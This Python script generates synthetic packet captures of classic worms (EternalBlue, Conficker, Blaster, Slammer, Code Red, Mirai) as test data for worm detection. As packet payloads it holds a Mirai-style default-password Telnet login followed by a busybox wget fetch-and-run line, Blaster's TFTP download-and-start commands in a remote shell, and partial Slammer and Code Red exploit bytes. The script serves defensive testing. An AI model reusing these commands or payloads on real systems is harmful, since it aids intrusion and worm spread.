#!/usr/bin/env python3
"""Generate small synthetic captures of classic network worms, for testing worm detection.

Each capture shows a worm the way it looks on the wire: how the first host gets infected,
what the exploit looks like, and the infected host then attacking others. The exploit
payloads are inert stand-ins (padding and markers in the right places), not working code.

  samples/worms/smb_eternalblue_worm.pcap   WannaCry-style: EternalBlue (MS17-010) + DoublePulsar over SMB, spreading host to host
  samples/worms/conficker_ms08067.pcap      Conficker-style: MS08-067 NetPathCanonicalize over SMB, copy served over HTTP
  samples/worms/blaster_dcom.pcap           Blaster-style: MS03-026 DCOM RPC on 135, shell on 4444, copy pulled over TFTP
  samples/worms/slammer_udp1434.pcap        SQL Slammer: one 376-byte UDP packet to 1434, sprayed at random addresses
  samples/worms/codered_http.pcap           Code Red: GET /default.ida?NNNN... overflow, then the web server attacks others
  samples/worms/wannacry_killswitch_scan.pcap  WannaCry on a host with no vulnerable neighbours: kill-switch lookup, then SMB scanning of the LAN and random internet addresses
  samples/worms/mirai_telnet.pcap           Mirai-style: Telnet login with a default password, busybox check, loader, then SYN scanning of 23/2323
"""
import random, struct, datetime, os, sys
from scapy.all import Ether, IP, TCP, UDP, Raw, wrpcap, conf

conf.verb = 0
OUT = os.path.join(os.path.dirname(os.path.abspath(__file__)), '..', 'samples', 'worms')
T0 = datetime.datetime(2026, 11, 30, 9, 0, 0, tzinfo=datetime.timezone.utc).timestamp()
GW = '00:1a:2b:3c:4d:01'


class Cap:
    def __init__(self, name, seed):
        self.name, self.pkts = name, []
        random.seed(seed)

    def mac(self, ip):
        if ip.startswith(('10.', '192.168.', '172.16.')):
            h = sum(int(x) for x in ip.split('.'))
            return '52:54:00:%02x:%02x:%02x' % (h % 256, int(ip.split('.')[2]) % 256, int(ip.split('.')[3]) % 256)
        return GW

    def add(self, t, src, dst, l4, data=b''):
        p = Ether(src=self.mac(src), dst=self.mac(dst)) / IP(src=src, dst=dst, ttl=128 if src.startswith(('10.', '192.168.')) else 113) / l4
        if data:
            p = p / Raw(load=data)
        p.time = T0 + t
        self.pkts.append(p)

    def syn(self, t, src, dst, dport, seq=None, answered=False):
        sp = random.randint(1025, 65000)
        s = seq if seq is not None else random.randint(1, 2**31)
        self.add(t, src, dst, TCP(sport=sp, dport=dport, flags='S', seq=s, window=8192))
        if answered:
            self.add(t + 0.001, dst, src, TCP(sport=dport, dport=sp, flags='SA', seq=random.randint(1, 2**31), ack=s + 1, window=8192))
            self.add(t + 0.002, src, dst, TCP(sport=sp, dport=dport, flags='R', seq=s + 1, window=0))

    def udp(self, t, src, dst, sport, dport, data):
        self.add(t, src, dst, UDP(sport=sport, dport=dport), data)

    def save(self):
        os.makedirs(OUT, exist_ok=True)
        self.pkts.sort(key=lambda p: p.time)
        wrpcap(os.path.join(OUT, self.name), self.pkts)
        print('%-32s %5d packets' % (self.name, len(self.pkts)))


class Tcp:
    def __init__(self, cap, c, s, sport, cport=None):
        self.cap, self.c, self.s, self.sp = cap, c, s, sport
        self.cp = cport or random.randint(49152, 65000)
        self.cs, self.ss = random.randint(1, 2**31), random.randint(1, 2**31)

    def send(self, t, fromc, flags, data=b''):
        if fromc:
            self.cap.add(t, self.c, self.s, TCP(sport=self.cp, dport=self.sp, flags=flags, seq=self.cs, ack=self.ss if 'A' in flags else 0, window=64240), data)
            self.cs = (self.cs + len(data) + (1 if ('S' in flags or 'F' in flags) else 0)) % 2**32
        else:
            self.cap.add(t, self.s, self.c, TCP(sport=self.sp, dport=self.cp, flags=flags, seq=self.ss, ack=self.cs if 'A' in flags else 0, window=65160), data)
            self.ss = (self.ss + len(data) + (1 if ('S' in flags or 'F' in flags) else 0)) % 2**32

    def open(self, t):
        self.send(t, True, 'S'); self.send(t + .001, False, 'SA'); self.send(t + .002, True, 'A')
        return t + .003

    def close(self, t):
        self.send(t, True, 'FA'); self.send(t + .001, False, 'FA'); self.send(t + .002, True, 'A')
        return t + .003

    def say(self, t, fromc, data, mss=1460):
        for i in range(0, len(data), mss):
            self.send(t, fromc, 'PA', data[i:i + mss]); t += .0005
        return t + .001


# ---------------- SMB1 ----------------
def nbss(msg):
    return b'\x00' + len(msg).to_bytes(3, 'big') + msg


def smb1(cmd, mid, words=b'', data=b'', status=0, resp=False, tid=0, uid=0, pid=0xfeff):
    h = b'\xffSMB' + bytes([cmd]) + struct.pack('<I', status) + bytes([0x18 | (0x80 if resp else 0)]) + struct.pack('<H', 0xc007)
    h += b'\0' * 12 + struct.pack('<HHHH', tid, pid, uid, mid)
    return nbss(h + bytes([len(words) // 2]) + words + struct.pack('<H', len(data)) + data)


def smb_negotiate(sess, t):
    dialects = b''.join(b'\x02' + d + b'\0' for d in (b'PC NETWORK PROGRAM 1.0', b'LANMAN1.0', b'Windows for Workgroups 3.1a', b'LM1.2X002', b'LANMAN2.1', b'NT LM 0.12'))
    t = sess.say(t, True, smb1(0x72, 1, data=dialects))
    t = sess.say(t, False, smb1(0x72, 1, words=struct.pack('<H', 5) + b'\0' * 32, resp=True))
    t = sess.say(t, True, smb1(0x73, 2, words=b'\xff\0\0\0' + b'\0' * 22, data=b'\0' * 8 + 'Windows 2000 2195\0Windows 2000 5.0\0'.encode('utf-16-le')))
    t = sess.say(t, False, smb1(0x73, 2, words=b'\xff\0\0\0\0\0', resp=True, uid=2048))
    path = ('\\\\%s\\IPC$' % sess.s).encode('utf-16-le') + b'\0\0'
    t = sess.say(t, True, smb1(0x75, 3, words=b'\xff\0\0\0\0\0\x01\0', data=b'\0' + path + b'?????\0', uid=2048))
    return sess.say(t, False, smb1(0x75, 3, words=b'\xff\0\0\0\0\0', resp=True, tid=2048, uid=2048))


def trans2_session_setup(mid, timeout, data):
    words = struct.pack('<HHHHBBHIHHHHHBBH', 12, len(data), 1, 0, 0, 0, 0, timeout, 0, 12, 66, len(data), 78, 1, 0, 0x000e)
    return smb1(0x32, mid, words=words, data=b'\0' * 13 + data, tid=2048, uid=2048)


def eternalblue(cap, attacker, victim, t, implant_ok=True):
    """Exploit, then talk to the DoublePulsar implant: ping (MID 65 -> 81) and upload the payload (MID 66 -> 82)."""
    s = Tcp(cap, attacker, victim, 445)
    t = s.open(t)
    t = smb_negotiate(s, t)
    # NT Trans with an oversized FEA list, then a run of Trans2 Secondary requests: the EternalBlue overflow
    nt = struct.pack('<BHIIIIIIIIBH', 1, 0, 30, 66512, 30, 0, 960, 0, 0, 0, 1, 0)[:38] + b'\0' * 2
    t = s.say(t, True, smb1(0xa0, 64, words=nt, data=b'\0' * 960, tid=2048, uid=2048))
    t = s.say(t, False, smb1(0xa0, 64, resp=True, tid=2048, uid=2048))
    for i in range(20):
        w = struct.pack('<HHHHHHHHH', 0, 65535, 0, 0, 0, 1024, 70, (1000 + i * 1024) % 65536, 0)
        t = s.say(t, True, smb1(0x33, 64, words=w, data=b'\x00' * 1024, tid=2048, uid=2048))
    # grooming connections that EternalBlue opens beside the main one
    for _ in range(3):
        g = Tcp(cap, attacker, victim, 445)
        tg = g.open(t)
        tg = g.say(tg, True, nbss(b'\xffSMB\x73' + b'\0' * 27 + b'\x00' * 2048))
        g.close(tg + .01)
    if implant_ok:
        t = s.say(t + .2, True, trans2_session_setup(65, 0x00ee3401, b''))
        t = s.say(t, False, smb1(0x32, 81, status=0xc0000002, resp=True, tid=2048, uid=2048))
        for i in range(3):
            t = s.say(t, True, trans2_session_setup(66, 0x001a8925, random.randbytes(4096)))
            t = s.say(t, False, smb1(0x32, 82, status=0xc0000002, resp=True, tid=2048, uid=2048))
    else:
        t = s.say(t + .2, True, trans2_session_setup(65, 0x00ee3401, b''))
        t = s.say(t, False, smb1(0x32, 65, status=0xc000000d, resp=True, tid=2048, uid=2048))
    return s.close(t + .05)


def background(cap, hosts, t_end, dns='10.0.0.1'):
    """Ordinary chatter: DNS and HTTPS, so the worm is not the only thing in the capture."""
    for i in range(int(t_end / 3)):
        c = random.choice(hosts)
        name = random.choice([b'www.microsoft.com', b'outlook.office365.com', b'www.google.com', b'update.example.org'])
        q = struct.pack('>HHHHHH', random.randint(1, 65535), 0x0100, 1, 0, 0, 0) + b''.join(bytes([len(x)]) + x for x in name.split(b'.')) + b'\0\0\1\0\1'
        cap.udp(i * 3 + random.random(), c, dns, random.randint(50000, 60000), 53, q)


def gen_smb_worm():
    cap = Cap('smb_eternalblue_worm.pcap', 17)
    lan = ['10.0.0.%d' % i for i in (10, 11, 12, 13, 14, 20, 21, 22, 23)]
    background(cap, lan, 90)
    # patient zero 10.0.0.10 scans the LAN on 445, then exploits whoever answers
    t = 2.0
    live = {'10.0.0.11', '10.0.0.12', '10.0.0.20', '10.0.0.21', '10.0.0.22'}
    for i in range(2, 60):
        ip = '10.0.0.%d' % i
        if ip != '10.0.0.10':
            cap.syn(t, '10.0.0.10', ip, 445, answered=ip in live); t += 0.02
    t = eternalblue(cap, '10.0.0.10', '10.0.0.11', t + 1)
    t = eternalblue(cap, '10.0.0.10', '10.0.0.20', t + 1)
    t = eternalblue(cap, '10.0.0.10', '10.0.0.21', t + 1, implant_ok=False)   # patched: implant never answers
    # the newly infected 10.0.0.20 starts scanning and exploiting in turn
    t += 10
    for i in range(2, 60):
        ip = '10.0.0.%d' % i
        if ip not in ('10.0.0.20', '10.0.0.10', '10.0.0.11'):
            cap.syn(t, '10.0.0.20', ip, 445, answered=ip in live); t += 0.02
    t = eternalblue(cap, '10.0.0.20', '10.0.0.22', t + 1)
    eternalblue(cap, '10.0.0.20', '10.0.0.12', t + 1)
    cap.save()


def gen_conficker():
    cap = Cap('conficker_ms08067.pcap', 8067)
    lan = ['10.10.0.%d' % i for i in (15, 31, 32, 40)]
    background(cap, lan, 60, dns='10.10.0.1')
    live = {'10.10.0.31', '10.10.0.32', '10.10.0.40'}
    t = 1.0
    for i in range(2, 50):
        ip = '10.10.0.%d' % i
        if ip != '10.10.0.15':
            cap.syn(t, '10.10.0.15', ip, 445, answered=ip in live); t += 0.03

    def ms08067(att, vic, t, port):
        s = Tcp(cap, att, vic, 445)
        t = smb_negotiate(s, s.open(t))
        pipe = '\\srvsvc'.encode('utf-16-le') + b'\0\0'
        t = s.say(t, True, smb1(0xa2, 4, words=b'\xff\0\0\0\0' + b'\0' * 43, data=b'\0' + pipe, tid=2048, uid=2048))
        t = s.say(t, False, smb1(0xa2, 4, words=b'\xff\0\0\0\0\0\x00\x40' + b'\0' * 60, resp=True, tid=2048, uid=2048))
        bind = struct.pack('<BBBBIHHI', 5, 0, 11, 3, 0x10, 72, 0, 1) + struct.pack('<HHIHBB', 4280, 4280, 0, 1, 1, 0)
        bind += bytes.fromhex('c84f324b7016d30112785a47bf6ee188') + struct.pack('<HH', 3, 0) + bytes.fromhex('045d888aeb1cc9119fe808002b104860') + struct.pack('<I', 2)
        t = s.say(t, True, smb1(0x25, 5, words=b'\0' * 32, data=b'\0\0\0' + bind, tid=2048, uid=2048))
        t = s.say(t, False, smb1(0x25, 5, resp=True, tid=2048, uid=2048))
        path = ('\\' + 'A' * 46 + '\\..\\..\\' + 'B' * 30).encode('utf-16-le') + b'\0\0'
        stub = b'\0' * 12 + path + b'\0' * 4 + b'\x02\0\0\0\x5c\0\0\0' + b'\x01\0\0\0'
        req = struct.pack('<BBBBIHHI', 5, 0, 0, 3, 0x10, 24 + len(stub), 0, 2) + struct.pack('<IHH', len(stub), 0, 31) + stub
        t = s.say(t, True, smb1(0x25, 6, words=b'\0' * 32, data=b'\0\0\0' + req, tid=2048, uid=2048))
        t = s.say(t, False, smb1(0x25, 6, resp=True, tid=2048, uid=2048))
        t = s.close(t + .05)
        # the victim fetches the worm from the attacker's little HTTP server
        h = Tcp(cap, vic, att, port)
        t2 = h.open(t + .4)
        t2 = h.say(t2, True, b'GET /ihoxyc HTTP/1.1\r\nAccept: */*\r\nUser-Agent: Mozilla/4.0 (compatible; MSIE 6.0; Windows NT 5.1)\r\nHost: %s:%d\r\nConnection: Keep-Alive\r\n\r\n' % (att.encode(), port))
        body = b'MZ\x90\x00' + b'\0' * 60 + b'This program cannot be run in DOS mode.\r\n' + random.randbytes(3000)
        t2 = h.say(t2, False, b'HTTP/1.1 200 OK\r\nContent-Type: application/octet-stream\r\nContent-Length: %d\r\n\r\n' % len(body) + body)
        h.close(t2)
        return t2 + .2

    t = ms08067('10.10.0.15', '10.10.0.31', t + 1, 4321)
    t = ms08067('10.10.0.15', '10.10.0.40', t + 1, 4321)
    t += 8
    for i in range(2, 50):
        ip = '10.10.0.%d' % i
        if ip not in ('10.10.0.31', '10.10.0.15'):
            cap.syn(t, '10.10.0.31', ip, 445, answered=ip in live); t += 0.03
    ms08067('10.10.0.31', '10.10.0.32', t + 1, 7801)
    cap.save()


def gen_blaster():
    cap = Cap('blaster_dcom.pcap', 2603)
    lan = ['10.20.0.%d' % i for i in (8, 40, 41)]
    background(cap, lan, 60, dns='10.20.0.1')
    live = {'10.20.0.40', '10.20.0.41'}

    def infect(att, vic, t):
        for i in range(20, 60):
            ip = '10.20.0.%d' % i
            if ip != att:
                cap.syn(t, att, ip, 135, answered=ip in live); t += 0.015
        s = Tcp(cap, att, vic, 135)
        t = s.open(t + .3)
        bind = struct.pack('<BBBBIHHI', 5, 0, 11, 3, 0x10, 72, 0, 127) + struct.pack('<HHIHBB', 5840, 5840, 0, 1, 1, 0)
        bind += bytes.fromhex('b84a9f4d1c7dcf11861e0020af6e7c57') + struct.pack('<HH', 0, 0) + bytes.fromhex('045d888aeb1cc9119fe808002b104860') + struct.pack('<I', 2)
        t = s.say(t, True, bind)
        t = s.say(t, False, struct.pack('<BBBBIHHI', 5, 0, 12, 3, 0x10, 60, 0, 127) + b'\0' * 44)
        stub = b'\x05\x00\x07\x00' + b'\0' * 40 + '\\\\FXNBFXFXNBFXFXFX'.encode('utf-16-le') + b'\x5c\x00' * 2 + b'\xcc' * 1200
        req = struct.pack('<BBBBIHHI', 5, 0, 0, 3, 0x10, 24 + len(stub), 0, 127) + struct.pack('<IHH', len(stub), 1, 4) + stub
        t = s.say(t, True, req)
        t = s.close(t + .05)
        sh = Tcp(cap, att, vic, 4444)
        t = sh.open(t + .5)
        t = sh.say(t, False, b'Microsoft Windows XP [Version 5.1.2600]\r\n(C) Copyright 1985-2001 Microsoft Corp.\r\n\r\nC:\\WINDOWS\\system32>')
        t = sh.say(t + .1, True, b'tftp -i %s GET msblast.exe\n' % att.encode())
        # the victim pulls the worm over TFTP from the attacker
        cp = random.randint(1025, 5000)
        cap.udp(t + .05, vic, att, cp, 69, b'\x00\x01msblast.exe\x00octet\x00')
        body = b'MZ\x90\x00' + b'\0' * 60 + random.randbytes(6176 - 64)
        tt = t + .06
        for b in range(0, len(body), 512):
            blk = b // 512 + 1
            cap.udp(tt, att, vic, 69, cp, b'\x00\x03' + struct.pack('>H', blk) + body[b:b + 512]); tt += .002
            cap.udp(tt, vic, att, cp, 69, b'\x00\x04' + struct.pack('>H', blk)); tt += .002
        t = sh.say(tt + .1, False, b'Transfer successful: 6176 bytes in 1 second, 6176 bytes/s\r\n\r\nC:\\WINDOWS\\system32>')
        t = sh.say(t + .1, True, b'start msblast.exe\n')
        t = sh.say(t, False, b'\r\nC:\\WINDOWS\\system32>')
        return sh.close(t + .2)

    t = infect('10.20.0.8', '10.20.0.40', 1.0)
    infect('10.20.0.40', '10.20.0.41', t + 6)
    cap.save()


SLAMMER = (b'\x04' + b'\x01' * 96 + b'\xdc\xc9\xb0\x42\xeb\x0e' + b'\x01' * 8 + b'\x70\xae\x42\x01\x70\xae\x42'
           + b'\x90' * 8 + b'\x68\xdc\xc9\xb0\x42\xb8\x01\x01\x01\x01\x31\xc9\xb1\x18\x50\xe2\xfd\x35'
           + b'ws2_32.dll' + b'\x00' * 4 + b'kernel32.dll' + b'\x00' * 4 + b'GetTickCount' + b'\x00' * 4 + b'socket' + b'\x00' * 2 + b'sendto')
SLAMMER = SLAMMER + b'\x90' * (376 - len(SLAMMER))


def gen_slammer():
    cap = Cap('slammer_udp1434.pcap', 1434)
    background(cap, ['192.168.5.20', '192.168.5.21', '192.168.5.33'], 30, dns='192.168.5.1')
    cap.udp(2.0, '198.51.100.77', '192.168.5.33', 1036, 1434, SLAMMER)
    t = 2.4
    for i in range(400):
        dst = '%d.%d.%d.%d' % (random.randint(1, 223), random.randint(0, 255), random.randint(0, 255), random.randint(1, 254))
        cap.udp(t, '192.168.5.33', dst, 1032, 1434, SLAMMER); t += 0.004
    cap.save()


CODERED = (b'GET /default.ida?' + b'N' * 224 + b'%u9090%u6858%ucbd3%u7801%u9090%u6858%ucbd3%u7801%u9090%u6858%ucbd3%u7801'
           b'%u9090%u9090%u8190%u00c3%u0003%u8b00%u531b%u53ff%u0078%u0000%u00=a HTTP/1.0\r\nContent-type: text/xml\r\nContent-length: 3379\r\n\r\n')


def gen_codered():
    cap = Cap('codered_http.pcap', 2001)
    background(cap, ['10.30.0.80', '10.30.0.12'], 40, dns='10.30.0.1')

    def hit(att, vic, t, answer):
        if not answer:
            cap.syn(t, att, vic, 80); return t + .01
        s = Tcp(cap, att, vic, 80)
        t = s.say(s.open(t), True, CODERED + b'\x90' * 1200)
        t = s.say(t, False, b'HTTP/1.1 404 Not Found\r\nServer: Microsoft-IIS/5.0\r\nContent-Length: 0\r\n\r\n')
        return s.close(t)

    t = hit('203.0.113.140', '10.30.0.80', 1.0, True)
    t += 3
    for i in range(160):
        dst = '%d.%d.%d.%d' % (random.randint(1, 223), random.randint(0, 255), random.randint(0, 255), random.randint(1, 254))
        t = hit('10.30.0.80', dst, t, i % 23 == 0)
    cap.save()


def gen_mirai():
    cap = Cap('mirai_telnet.pcap', 23)
    background(cap, ['192.168.1.23', '192.168.1.40'], 40, dns='192.168.1.1')
    s = Tcp(cap, '203.0.113.9', '192.168.1.23', 23)
    t = s.open(1.0)
    for line, reply in [(None, b'\r\n(none) login: '), (b'root\r\n', b'Password: '), (b'xc3511\r\n', b'\r\n\r\nBusyBox v1.19.4 built-in shell (ash)\r\n# '),
                        (b'enable\r\n', b'# '), (b'system\r\n', b'# '), (b'shell\r\n', b'# '), (b'sh\r\n', b'# '),
                        (b'/bin/busybox MIRAI\r\n', b'MIRAI: applet not found\r\n# '),
                        (b'/bin/busybox wget http://203.0.113.9/bins/mirai.arm7 -O - > dvrHelper; /bin/busybox chmod 777 dvrHelper\r\n', b'# '),
                        (b'./dvrHelper telnet.arm7\r\n', b'# ')]:
        if line:
            t = s.say(t + .3, True, line)
        t = s.say(t + .05, False, reply)
    s.close(t + .1)
    # the camera, now a bot, scans for more Telnet devices; Mirai sets the SYN sequence number to the target address
    t += 3
    for i in range(250):
        dst = '%d.%d.%d.%d' % (random.randint(1, 223), random.randint(0, 255), random.randint(0, 255), random.randint(1, 254))
        seq = struct.unpack('>I', bytes(int(x) for x in dst.split('.')))[0]
        cap.syn(t, '192.168.1.23', dst, 23 if i % 10 else 2323, seq=seq); t += 0.01
    cap.save()


def gen_wannacry_scan():
    cap = Cap('wannacry_killswitch_scan.pcap', 2017)
    host = '192.168.1.105'
    background(cap, [host, '192.168.1.20', '192.168.1.31'], 60, dns='192.168.1.1')
    name = b'iuqerfsodp9ifjaposdfjhgosurijfaewrwergwea.com'
    q = b''.join(bytes([len(x)]) + x for x in name.split(b'.')) + b'\0\0\1\0\1'
    cap.udp(3.0, host, '192.168.1.1', 51234, 53, struct.pack('>HHHHHH', 0x5a17, 0x0100, 1, 0, 0, 0) + q)
    cap.udp(3.02, '192.168.1.1', host, 53, 51234, struct.pack('>HHHHHH', 0x5a17, 0x8183, 1, 0, 0, 0) + q)   # NXDOMAIN: WannaCry carries on
    t = 4.0
    for i in range(1, 255):                 # the local /24 first: patched or firewalled hosts reset or ignore it
        ip = '192.168.1.%d' % i
        if ip != host:
            cap.syn(t, host, ip, 445, answered=False); t += 0.01
    for i in range(220):                    # then random internet addresses, each tried with a retransmission
        dst = '%d.%d.%d.%d' % (random.choice([x for x in range(1, 224) if x not in (10, 127, 172, 192)]), random.randint(0, 255), random.randint(0, 255), random.randint(1, 254))
        sp, seq = random.randint(1025, 65000), random.randint(1, 2**31)
        for k in range(2):
            cap.add(t + k * 3, host, dst, TCP(sport=sp, dport=445, flags='S', seq=seq, window=8192))
        t += 0.05
    cap.save()


if __name__ == '__main__':
    gen_wannacry_scan(); gen_smb_worm(); gen_conficker(); gen_blaster(); gen_slammer(); gen_codered(); gen_mirai()
